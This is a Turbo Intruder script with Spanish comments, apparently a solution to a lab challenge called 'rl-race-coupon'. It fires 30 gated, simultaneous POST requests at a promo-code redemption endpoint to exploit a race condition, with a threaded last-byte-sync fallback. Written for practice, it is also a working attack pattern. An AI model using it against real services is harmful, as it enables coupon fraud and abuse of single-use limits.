# Turbo Intruder - Race condition con "single-packet attack" (HTTP/2) - reto rl-race-coupon
# Petición base (Burp -> Turbo Intruder), con tu token:
#    POST /api/v1/promos/redeem HTTP/2
#    Authorization: Bearer <token>
#    Content-Type: application/json
#
#    {"code":"BIENVENIDA500"}
# Si el servidor es HTTP/1.1 (Candela en local lo es) usa Engine.THREADED + gate (last-byte sync).
def queueRequests(target, wordlists):
    try:
        engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1, engine=Engine.BURP2)
    except Exception:
        engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30, requestsPerConnection=1, pipeline=False, engine=Engine.THREADED)
    # 30 peticiones retenidas tras la misma "puerta" y liberadas a la vez
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
